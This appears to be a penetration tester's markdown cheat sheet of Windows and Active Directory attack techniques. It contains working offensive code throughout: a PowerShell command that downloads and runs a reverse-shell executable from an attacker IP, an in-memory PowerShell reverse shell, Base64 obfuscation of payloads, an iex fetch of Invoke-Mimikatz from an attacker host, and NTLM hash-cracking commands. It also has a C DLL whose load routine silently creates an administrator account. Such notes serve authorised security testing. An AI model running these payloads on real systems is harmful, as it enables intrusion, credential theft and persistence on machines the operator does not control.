# Misc

Mount local folder as network share using `xfreerdp`:

```shell
xfreerdp3 /v:<target ip> /u:<domain>\\<user> /p:<password> /drive:<Local folder>,<RDP Network Share>
```

### Cracking


Enable logging on `mimikatz` (useful for long e continuous outputs):

```shell
# Set the log file for the next command
log <log file path>
<mimikatz command>
```

Force computer policy sync with DC:

```powershell
gpupdate /force
```

Crack NTLM hash with `hashcat`:

```shell
hashcat -m 1000 <hashes file> <wordlist>
```

Crack NetNTLMv2 hash with `hashcat`:

```shell
hashcat -m 5600 <hashes file> <wordlist>
```

Crack Net-NTLMv1 challenges and response with `john`:

```shell
# hash with format username:client:lmhash:nthash:challenge
john --format=netntlm hash.txt [--wordlist=/path/to/wordlist.txt]
```


Manually Import the Active Directory PowerShell module (copy it from a Windows Server instance having the module installed):

```powershell
Import-Module Microsoft.ActiveDirectory.Management.dll
Import-Module ActiveDirectory.psd1
```

where:

- **Microsoft.ActiveDirectory.Management.dll**: generally located at `C:\Windows\Microsoft.NET\assembly\GAC_64\Microsoft.ActiveDirectory.Management`
- **ActiveDirectory.psd1**: generally located at `C:\Windows\System32\WindowsPowerShell\v1.0\Modules\ActiveDirectory`

Execute DLL (useful for testing purposes):

```shell
rundll32.exe <dll path>,<dll entry point>
```

Get Windows Event object:

```powershell
Get-WinEvent -FilterHashtable @{Logname=<event type>,ID=<event ID>} -MaxEvents 1 | Format-List -Property *
```

**Note**: event type is generally 'Security'

Download reverse shell for a Metasploit listener:

```powershell
powershell -c "(New-Object System.Net.WebClient).Downloadfile('[http://10.9.6.99:8099/revshell.exe',](http://10.9.6.99:8099/revshell.exe',) 'revshell.exe') ; Start-Process revshell.exe -Wait"
```

**Note**: `Start Process` is launched with the `-Wait` option since otherwise session could be immediately closed.

In-memory PowerShell reverse shell:

```powershell
$client = New-Object System.Net.Sockets.TCPClient('<attacker ip>',<attacker port>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i= $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback= (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte =([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

Prepare and execute Base64 obfuscated reverse shell:

```powershell
# Base64 Encode unicode string
[System.Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('<string payload>')

# Base64 Encode unicode file content
[System.Convert]::ToBase64String(([System.Text.Encoding]::Unicode.GetBytes([System.Text.Encoding]::UTF8.GetString([System.IO.File]::ReadAllBytes('<file to encode>')))))

# Run encoded command
powershell -e <encoded command>
```

**Note**: Must read strings with Unicode encoding!

Same can be achieved in Linux using `iconv`:

```shell
iconv -f UTF-8 -t UTF-16LE "<file to encode>" | base64 -w0
```

Scan open TCP ports with PowerShell:

```powershell
1..1024 | % {echo ((new-object Net.Sockets.TcpClient).Connect("<Target Machine>",$_)) "Port $_ is open!"} 2>$null

1..20 | % { $a = $_; write-host "------"; write-host "10.0.0.$a"; 22,53,80,445 | % {echo ((new-object Net.Sockets.TcpClient).Connect("10.1.1.$a",$_)) "Port $_ is open!"} 2>$null}
```

Use PowerSploit's `Invoke-Mimikatz.ps1` script to run mimikatz in memory:

```powershell
iex (iwr -UseBasicParsing http://<attacker ip>/Invoke-Mimikatz.ps1)
```

```powershell
# Run any mimikatz command
Inovke-Mimikatz -Command "<mimikatz command(s)>"
```

If the "AmbiguousMatchException" is raised, try to patch the `Invoke-Mimikatz.ps1` script as follows:

- Change the following line:   `$GetProcAddress = $UnsafeNativeMethods.GetMethod('GetProcAddress')`
- To: `$GetProcAddress = $UnsafeNativeMethods.GetMethod('GetProcAddress', [reflection.bindingflags] "Public,Static", $null, [System.Reflection.CallingConventions]::Any, @((New-Object System.Runtime.InteropServices.HandleRef).GetType(), [string]), $null);`

Reference: [https://github.com/mitre/caldera/issues/38#issuecomment-396055260](https://github.com/mitre/caldera/issues/38#issuecomment-396055260)

### Clock Skew

If "Clock skew too great" error is obtained, sync the attacking machine with the DC:

```shell
ntpdate <DC IP>
```

or use `faketime` when launching `GetUserSPNs` script (useful when cannot update attacking machine system date):

```shell
faketime "$(sudo ntpdate <DC IP> 2>/dev/null | cut -d '(' -f 1)"
```

If working in a pivoted scenario and the NTP is not directly reachable, pivot UDP port `123` with `socat`:

```shell
# On pivot machine
socat TCP4-LISTEN:5555,fork UDP4:<DC-IP>:123

# On attacker machine
socat -T15 UDP4-LISTEN:123,fork TCP4:<Relay-IP>:5555
ntpdate <attacker machine ip>
```

### DLLs

Generic DLL template:

```c
#include <windows.h> 

int doSomeAction()
{
	// Implement something cool
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
        doSomeAction();
        break;
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

DLL template script to programatically add user (as administrator):

```c
#pragma comment(lib, "Netapi32.lib")
#include <windows.h> 
#include <lm.h>
#include <stdio.h>

void AddUserToWindows(const wchar_t *username, const wchar_t *password) {
    USER_INFO_1 ui;
    DWORD dwError = 0;

    // Initialize user information
    ui.usri1_name = (LPWSTR)username;
    ui.usri1_password = (LPWSTR)password;
    ui.usri1_priv = USER_PRIV_USER;  // Standard user (not admin by default)
    ui.usri1_home_dir = NULL;
    ui.usri1_comment = NULL;
    ui.usri1_flags = UF_SCRIPT; // Default user settings
    ui.usri1_script_path = NULL;

    // Add user
    NET_API_STATUS status = NetUserAdd(NULL, 1, (LPBYTE)&ui, &dwError);
    
    if (status == NERR_Success) {
        wprintf(L"User '%s' added successfully.\n", username);
    } else {
        wprintf(L"Failed to add user. Error code: %d\n", status);
    }
}

void AddUserToGroup(const wchar_t *username, const wchar_t *group) {
    LOCALGROUP_MEMBERS_INFO_3 lgmi;
    lgmi.lgrmi3_domainandname = (LPWSTR)username;

    // Add user to the specified group
    NET_API_STATUS status = NetLocalGroupAddMembers(NULL, group, 3, (LPBYTE)&lgmi, 1);
    
    if (status == NERR_Success) {
        wprintf(L"User '%s' added to group '%s' successfully.\n", username, group);
    } else {
        wprintf(L"Failed to add user to group '%s'. Error code: %d\n", group, status);
    }
}

int doSomeAction()
{
    const wchar_t *username = L"<new username>";  // Change this to the desired username
    const wchar_t *password = L"<password>"; // Change to a secure password
    const wchar_t *group = L"Administrators";   // Add user to Administrators group

    // Add the user
    AddUserToWindows(username, password);

    // Add user to the "Administrators" group
    AddUserToGroup(username, group);
    
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
        doSomeAction();
        break;
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

Compile DLL:

```shell
x86_64-w64-mingw32-gcc -shared -o <output dll path> <input .c file> [-lnetapi32]
```

**Note**:

- `-lnetapi32` is required when using functions from `Netapi32.lib`